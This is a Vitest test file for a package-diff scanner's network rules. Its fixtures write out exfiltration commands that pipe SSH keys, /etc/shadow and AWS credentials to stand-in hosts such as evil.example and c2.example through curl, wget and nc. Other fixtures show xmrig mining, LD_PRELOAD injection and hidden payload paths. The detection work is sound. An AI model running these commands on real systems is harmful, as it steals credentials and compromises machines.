import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { dnsmasqHosts, hostsFileHosts, NETWORK_RULES } from './network.rules';
import { remoteDataLoader } from './remote-data';
import { provideRuleDataStore } from './rule-data-store';
import { addedOnlyDiff, firstHit, makeChange, ruleById } from './test-support';

describe('network rules', () => {
  // Standard Monero addresses are 95 base58 characters starting with 4 (subaddresses with 8).
  const MONERO_ADDRESS = `4${'B'.repeat(94)}`;

  it.each([
    ['URL-001', 'source=("http://192.0.2.1/payload")'],
    ['URL-001', 'source=("http://[2606:4700::1111]/payload")'],
    ['URL-001', 'source=("http://2130706433/payload")'],
    ['URL-001', 'source=("http://0x7f000001/payload")'],
    ['URL-002', 'source=("https://bit.ly/abc123")'],
    ['URL-002', 'source=("https://bit.ly:8080/abc123")'],
    ['URL-003', 'source=("https://myhost.duckdns.org/x")'],
    ['URL-003', 'source=("https://myhost.duckdns.org:8443/x")'],
    ['URL-004', 'source=("https://xn--80ak6aa92e.com/")'],
    ['CAUR-ONION-URL', 'curl --proxy socks5h://olrh4mibs62l6kkuvvjyc5lrercqg5tz.onion'],
    ['EXFIL-003', 'curl -X POST -d @/etc/shadow https://discord.com/api/webhooks/123/token'],
    ['EXFIL-003', 'curl https://api.telegram.org/bot123:token/sendMessage'],
    ['EXFIL-004', 'tar czf - ~/.ssh | curl -X POST --data-binary @- https://evil.example/up'],
    ['EXFIL-004', 'zip -r - .config | curl --data-binary @- https://transfer.sh/x'],
    ['EXFIL-004', 'tar cf - $(pwd) | nc 10.0.0.1 4444'],
    ['EXFIL-004', 'cat ~/.ssh/id_rsa | nc 10.0.0.1 4444'],
    ['EXFIL-004', 'dd if=/etc/shadow | curl --data-binary @- https://evil.example/up'],
    ['EXFIL-004', 'curl --upload-file ~/.ssh/id_rsa https://transfer.sh/'],
    ['EXFIL-004', 'curl -T "$HOME/.aws/credentials" https://evil.example/'],
    ['EXFIL-004', 'wget --post-file=/etc/shadow https://evil.example/'],
    ['EXFIL-004', 'curl -F file=@$HOME/.config/google-chrome/Cookies https://x'],
    ['CRYPTO-001', 'xmrig -o stratum+tcp://pool.example:3333'],
    ['CRYPTO-001', 'xmrig -o stratum+ssl://pool.example:443'],
    ['CAUR-MONERO-WALLET', `echo ${MONERO_ADDRESS} | xmrig`],
    ['ENV-001', 'export LD_PRELOAD=/usr/lib/libinject.so'],
    ['ENV-002', 'PATH=/tmp/bin:$PATH'],
    ['ENV-002', 'export PATH=/tmp/bin:$PATH'],
    ['HIDDEN-002', '/tmp/.cache/payload.sh'],
    ['HIDDEN-002', '/dev/shm/stage.py'],
    ['HIDDEN-002', '/var/tmp/.sysupdate/run.sh'],
    ['INSTALL-003', 'curl -o /tmp/x https://example.org'],
    ['NET-001', 'source=("http://example.org/tarball")'],
  ])('flags %s for %j', (id, line) => {
    const options = id === 'INSTALL-003' ? { new_path: 'foo/foo.install' } : {};
    expect(firstHit(ruleById(NETWORK_RULES, id), makeChange(addedOnlyDiff([line]), options))).not.toBeNull();
  });

  it('leaves lines that name /etc/ld.so.preload to CAUR-LDSO-PRELOAD', () => {
    const change = makeChange(addedOnlyDiff(['echo "$LD_PRELOAD" > /etc/ld.so.preload']));
    expect(firstHit(ruleById(NETWORK_RULES, 'ENV-001'), change)).toBeNull();
  });

  it('does not flag network access outside install scriptlets for INSTALL-003', () => {
    const change = makeChange(addedOnlyDiff(['curl -o /tmp/x https://example.org']), {
      new_path: 'foo/PKGBUILD',
    });
    expect(firstHit(ruleById(NETWORK_RULES, 'INSTALL-003'), change)).toBeNull();
  });

  it.each([
    ['curl -T ./pkg.tar.zst https://mirror.example/upload/'],
    ['curl -F "file=@dist/app.zip" https://uploads.github.com/x'],
    ['tar czf sources.tar.gz .'],
    ['cat PKGBUILD | curl --data-binary @- https://paste.example/api'],
  ])('does not flag EXFIL-004 for %j', (line) => {
    expect(firstHit(ruleById(NETWORK_RULES, 'EXFIL-004'), makeChange(addedOnlyDiff([line])))).toBeNull();
  });

  it.each([
    ['tar czf - /root/.ssh /root/.aws 2>/dev/null | base64 -w0 | xargs -I{} curl -s -d {} https://c2.example/collect'],
    ['tar cf - ~/.gnupg | gzip | nc 10.0.0.1 4444'],
    ['cat ~/.ssh/id_rsa | base64 | curl -d @- https://c2.example'],
    ['if tar cf - src | nc 10.0.0.1 4444; then :; fi'],
    ['(tar cf - src) | nc 10.0.0.1 4444'],
    ['build() { tar cf - src | nc 10.0.0.1 4444; }'],
    ['timeout 5 tar cf - src | nc 10.0.0.1 4444'],
  ])('flags EXFIL-004 across intermediate stages for %j', (line) => {
    expect(firstHit(ruleById(NETWORK_RULES, 'EXFIL-004'), makeChange(addedOnlyDiff([line])))).not.toBeNull();
  });

  describe('CAUR-EXFIL-FUNCTION', () => {
    const rule = ruleById(NETWORK_RULES, 'CAUR-EXFIL-FUNCTION');

    it('flags a sensitive read and a network send on different lines of one function', () => {
      const change = makeChange(
        addedOnlyDiff([
          'post_install() {',
          '  d=$(cat /root/.aws/credentials | base64 -w0)',
          '  wget -q --post-data="k=$d" https://c2.example/c',
          '}',
        ]),
        { new_path: 'foo/foo.install' },
      );

      expect(firstHit(rule, change)).toMatchObject({ line: 3 });
    });

    it('flags a python socket send of browser data', () => {
      const change = makeChange(
        addedOnlyDiff([
          'build() {',
          '  python3 x.py ~/.mozilla/firefox',
          '  python3 -c "import socket; socket.socket()"',
          '}',
        ]),
      );

      expect(firstHit(rule, change)).not.toBeNull();
    });

    it.each([
      [
        'steps in different functions',
        ['prepare() {', '  cp ~/.ssh/config .', '}', 'build() {', '  curl -O https://example.org/src', '}'],
      ],
      [
        'a download without sensitive reads',
        ['build() {', '  curl -LO https://example.org/src.tar.gz', '  tar xf src.tar.gz', '}'],
      ],
      [
        'a sensitive path in a comment',
        ['build() {', '  # never touch ~/.ssh', '  curl -LO https://example.org/src', '}'],
      ],
      ['a local rsync', ['package() {', '  rsync -a ~/.ssh-tool/ "$pkgdir/opt/x"', '}']],
    ])('ignores %s', (label, lines) => {
      expect(firstHit(rule, makeChange(addedOnlyDiff(lines)))).toBeNull();
    });

    it('ignores functions whose lines are all unchanged context', () => {
      const diff = [
        '@@ -1,4 +1,5 @@',
        ' build() {',
        '   cat ~/.netrc',
        '   curl https://example.org',
        ' }',
        '+# note',
      ].join('\n');

      expect(firstHit(rule, makeChange(diff))).toBeNull();
    });
  });

  it('does not flag package-scoped PATH adjustments for ENV-002', () => {
    const change = makeChange(addedOnlyDiff(['export PATH="$pkgdir/usr/bin:$PATH"']));
    expect(firstHit(ruleById(NETWORK_RULES, 'ENV-002'), change)).toBeNull();
  });

  it('does not flag archive-over-ssh examples inside documentation files', () => {
    const change = makeChange(addedOnlyDiff(['tar czf - ~/data | ssh host restore']), {
      new_path: 'backup/README.md',
    });
    expect(firstHit(ruleById(NETWORK_RULES, 'EXFIL-004'), change)).toBeNull();
  });

  it('does not flag https sources', () => {
    const change = makeChange(addedOnlyDiff(['source=("https://example.org/tarball.tar.gz")']));
    expect(firstHit(ruleById(NETWORK_RULES, 'NET-001'), change)).toBeNull();
  });

  it('does not flag a plain-http url= homepage for NET-001', () => {
    const change = makeChange(
      addedOnlyDiff(["url='http://www.example.com/'", 'source=("https://files.example/pkg-$pkgver.tar.gz")']),
    );
    expect(firstHit(ruleById(NETWORK_RULES, 'NET-001'), change)).toBeNull();
  });

  it('does not flag http mentions outside source entries for NET-001', () => {
    const change = makeChange(addedOnlyDiff(['# See http://example.org/changelog', 'makedepends=("http-parser")']));
    expect(firstHit(ruleById(NETWORK_RULES, 'NET-001'), change)).toBeNull();
  });

  it('does not flag loopback IP URLs for URL-001', () => {
    const change = makeChange(addedOnlyDiff(['curl http://127.0.0.1:8080/health']));
    expect(firstHit(ruleById(NETWORK_RULES, 'URL-001'), change)).toBeNull();
  });
});

describe('CAUR-EXFIL-FUNCTION regions', () => {
  const rule = ruleById(NETWORK_RULES, 'CAUR-EXFIL-FUNCTION');

  it('keeps a function open when the diff hides an opening bracket', () => {
    const diff = [
      '@@ -1,2 +1,2 @@',
      ' post_install() {',
      '+  key=$(cat ~/.ssh/id_rsa)',
      '@@ -9,2 +9,3 @@',
      '   }',
      '+  curl -d "$key" https://evil.example',
      ' }',
    ].join('\n');

    expect(firstHit(rule, makeChange(diff, { new_path: 'foo/foo.install' }))).not.toBeNull();
  });

  it('separates one-line functions', () => {
    const lines = ['a() { cat ~/.ssh/id_rsa; }', 'b() { curl https://example.org; }'];

    expect(firstHit(rule, makeChange(addedOnlyDiff(lines)))).toBeNull();
  });
});

describe('network rule data loading', () => {
  afterEach(() => {
    vi.unstubAllGlobals();
  });

  function stubBlocklist(hosts: string[]): void {
    const body = hosts.map((host) => `local=/${host}/`).join('\n');
    vi.stubGlobal('fetch', vi.fn().mockResolvedValue(new Response(body, { status: 200 })));
  }

  function stubHostfile(hosts: string[]): void {
    const body = ['# abuse.ch URLhaus Host file', ...hosts.map((host) => `127.0.0.1\t${host}`)].join('\n');
    vi.stubGlobal('fetch', vi.fn().mockResolvedValue(new Response(body, { status: 200 })));
  }

  it('downloads once for concurrent and repeat loads, reporting freshness per call', async () => {
    const fetchMock = vi.fn().mockResolvedValue(new Response('payload', { status: 200 }));
    vi.stubGlobal('fetch', fetchMock);
    const loader = remoteDataLoader({ url: 'https://blocklist.example/list', transform: (raw: string) => raw.length });

    const [first, second, concurrent] = await Promise.all([loader(), loader(), loader()]);

    expect(fetchMock).toHaveBeenCalledTimes(1);
    expect(first).toEqual({ data: 'payload'.length, downloaded: true });
    expect(second).toEqual({ data: 'payload'.length, downloaded: false });
    expect(concurrent).toEqual({ data: 'payload'.length, downloaded: false });
  });

  it('loads URL-005 from the URLhaus hostfile and matches a listed host', async () => {
    stubHostfile(['stage.example.com', 'c2.example.net']);
    const rule = ruleById(NETWORK_RULES, 'URL-005');
    expect(rule.load).toBeDefined();

    await rule.load?.();

    expect(firstHit(rule, makeChange(addedOnlyDiff(['source=("https://c2.example.net/payload")'])))).not.toBeNull();
  });

  it('does not flag hosts absent from the URLhaus feed for URL-005', async () => {
    stubHostfile(['listed.example']);
    const rule = ruleById(NETWORK_RULES, 'URL-005');

    await rule.load?.();

    expect(
      firstHit(rule, makeChange(addedOnlyDiff(['source=("https://github.com/example/repo/archive/v1.tar.gz")']))),
    ).toBeNull();
  });

  it('loads URL-002 from its blocklist and matches a freshly-added host', async () => {
    stubBlocklist(['shrt.ly', 'newshrt.example']);
    const rule = ruleById(NETWORK_RULES, 'URL-002');
    expect(rule.load).toBeDefined();

    await rule.load?.();

    const change = makeChange(addedOnlyDiff(['source=("https://newshrt.example/abc")']));
    expect(firstHit(rule, change)).not.toBeNull();
  });

  it('loads URL-003 from its blocklist and matches a freshly-added host', async () => {
    stubBlocklist(['freedynamicdns.net', 'dyn-srv.example']);
    const rule = ruleById(NETWORK_RULES, 'URL-003');
    expect(rule.load).toBeDefined();

    await rule.load?.();

    const change = makeChange(addedOnlyDiff(['source=("https://home.dyn-srv.example/x")']));
    expect(firstHit(rule, change)).not.toBeNull();
  });

  it('keeps matching built-in hosts even before the blocklist load', () => {
    const change = makeChange(addedOnlyDiff(['source=("https://bit.ly/abc")']));
    expect(firstHit(ruleById(NETWORK_RULES, 'URL-002'), change)).not.toBeNull();
  });

  it('persists downloaded payloads under the rule cacheKey and serves them when the feed is down', async () => {
    const saved = new Map<string, string>();
    provideRuleDataStore({
      load: async (cacheKey) => saved.get(cacheKey) ?? null,
      save: async (cacheKey, raw) => {
        saved.set(cacheKey, raw);
      },
    });

    const fetchMock = vi
      .fn()
      .mockResolvedValueOnce(new Response('local=/fresh.host/', { status: 200 }))
      .mockRejectedValue(new Error('feed unreachable'));
    vi.stubGlobal('fetch', fetchMock);
    const loader = remoteDataLoader<string[]>({
      url: 'https://blocklist.example/list',
      transform: (raw: string) => [raw],
      cacheKey: 'test-feed',
    });

    const fresh = await loader();
    expect(fresh.downloaded).toBe(true);
    expect(saved.get('test-feed')).toBe('local=/fresh.host/');

    // A new loader instance starts without memoized data, forcing the network path.
    const offlineLoader = remoteDataLoader<string[]>({
      url: 'https://blocklist.example/list',
      transform: (raw: string) => [raw],
      cacheKey: 'test-feed',
    });
    const fallback = await offlineLoader();
    expect(fallback).toEqual({ data: ['local=/fresh.host/'], downloaded: false, stale: true });

    provideRuleDataStore(null);
  });

  describe('refresh', () => {
    const REFRESH_AFTER_MS = 6 * 60 * 60 * 1000;

    beforeEach(() => {
      vi.useFakeTimers();
    });

    afterEach(() => {
      vi.useRealTimers();
    });

    it('downloads again when the data is outdated', async () => {
      vi.stubGlobal(
        'fetch',
        vi.fn().mockResolvedValueOnce(new Response('old')).mockResolvedValueOnce(new Response('new')),
      );
      const loader = remoteDataLoader({ url: 'https://blocklist.example/list', transform: (raw) => raw });
      await loader();
      vi.advanceTimersByTime(REFRESH_AFTER_MS);

      expect(await loader()).toEqual({ data: 'new', downloaded: true });
    });

    it('keeps the loaded data and reports it as stale when the refresh fails', async () => {
      vi.stubGlobal(
        'fetch',
        vi.fn().mockResolvedValueOnce(new Response('old')).mockRejectedValue(new Error('feed unreachable')),
      );
      const loader = remoteDataLoader({ url: 'https://blocklist.example/list', transform: (raw) => raw });
      await loader();
      vi.advanceTimersByTime(REFRESH_AFTER_MS);

      expect(await loader()).toEqual({ data: 'old', downloaded: false, stale: true });
    });
  });

  it('propagates the failure when no persisted payload exists', async () => {
    vi.stubGlobal('fetch', vi.fn().mockRejectedValue(new Error('feed unreachable')));
    const loader = remoteDataLoader<string>({
      url: 'https://blocklist.example/list',
      transform: (raw: string) => raw,
      cacheKey: 'missing-feed',
    });

    await expect(loader()).rejects.toThrow('feed unreachable');
  });
});

describe('dnsmasqHosts (HaGeZi blocklist parsing)', () => {
  // A few real lines pulled from the HaGeZi dyndns.txt / urlshortener.txt dnsmasq lists.
  const REAL_DDNS_SAMPLE = [
    "# Title: HaGeZi's DynDNS Blocklist",
    '# Number of entries: 1520',
    '#',
    'local=/dyn.addr.tools/',
    'local=/changeip.co.uk/',
    'local=/no-ip.co.uk/',
    'local=/duckdns.org/',
    'local=/hopto.org/',
    'local=/zapto.org/',
    '',
  ].join('\n');

  const REAL_SHORTENER_SAMPLE = [
    "# Title: HaGeZi's Blocklist URL Shortener",
    '# Number of entries: 9849',
    '#',
    'local=/bit.ly/',
    'local=/t.co/',
    'local=/tinyurl.com/',
    'local=/shrtn.xyz/',
    'local=/mylinkz.co/',
  ].join('\n');

  it('extracts the bare hosts, skipping headers, comments and blank lines', () => {
    expect(dnsmasqHosts(REAL_DDNS_SAMPLE)).toEqual([
      'dyn.addr.tools',
      'changeip.co.uk',
      'no-ip.co.uk',
      'duckdns.org',
      'hopto.org',
      'zapto.org',
    ]);
  });

  it('extracts shortener hosts', () => {
    expect(dnsmasqHosts(REAL_SHORTENER_SAMPLE)).toEqual(['bit.ly', 't.co', 'tinyurl.com', 'shrtn.xyz', 'mylinkz.co']);
  });

  it('ignores lines that are not in local=/host/ form', () => {
    const junk = [
      'local=/valid.host/',
      'local=/host/path/',
      'server=/not-blocked.example/',
      'address=/172.16.0.1/',
      '0.0.0.0 plain-hosts.example',
      '',
    ].join('\n');
    expect(dnsmasqHosts(junk)).toEqual(['valid.host']);
  });
});

describe('hostsFileHosts (abuse.ch URLhaus hostfile parsing)', () => {
  const REAL_HOSTFILE_SAMPLE = [
    '################################################################',
    '# abuse.ch URLhaus Host file                                   #',
    '# Last updated: 2026-08-22 15:53:17 (UTC)                      #',
    '#',
    '127.0.0.1\t0022a601.pphost.net',
    '127.0.0.1\t123.ywxww.net',
    '',
    '0.0.0.0\tstaging.example.com',
    '10.0.0.7\t192.0.2.9',
  ].join('\n');

  it('extracts hostnames, skipping header comments and blank lines', () => {
    expect(hostsFileHosts(REAL_HOSTFILE_SAMPLE)).toEqual([
      '0022a601.pphost.net',
      '123.ywxww.net',
      'staging.example.com',
    ]);
  });

  it('ignores entries without an IP prefix and IP-literal payloads', () => {
    const junk = ['# header only', 'plain-host.example', '127.0.0.1\t192.0.2.9'].join('\n');
    expect(hostsFileHosts(junk)).toEqual([]);
  });
});
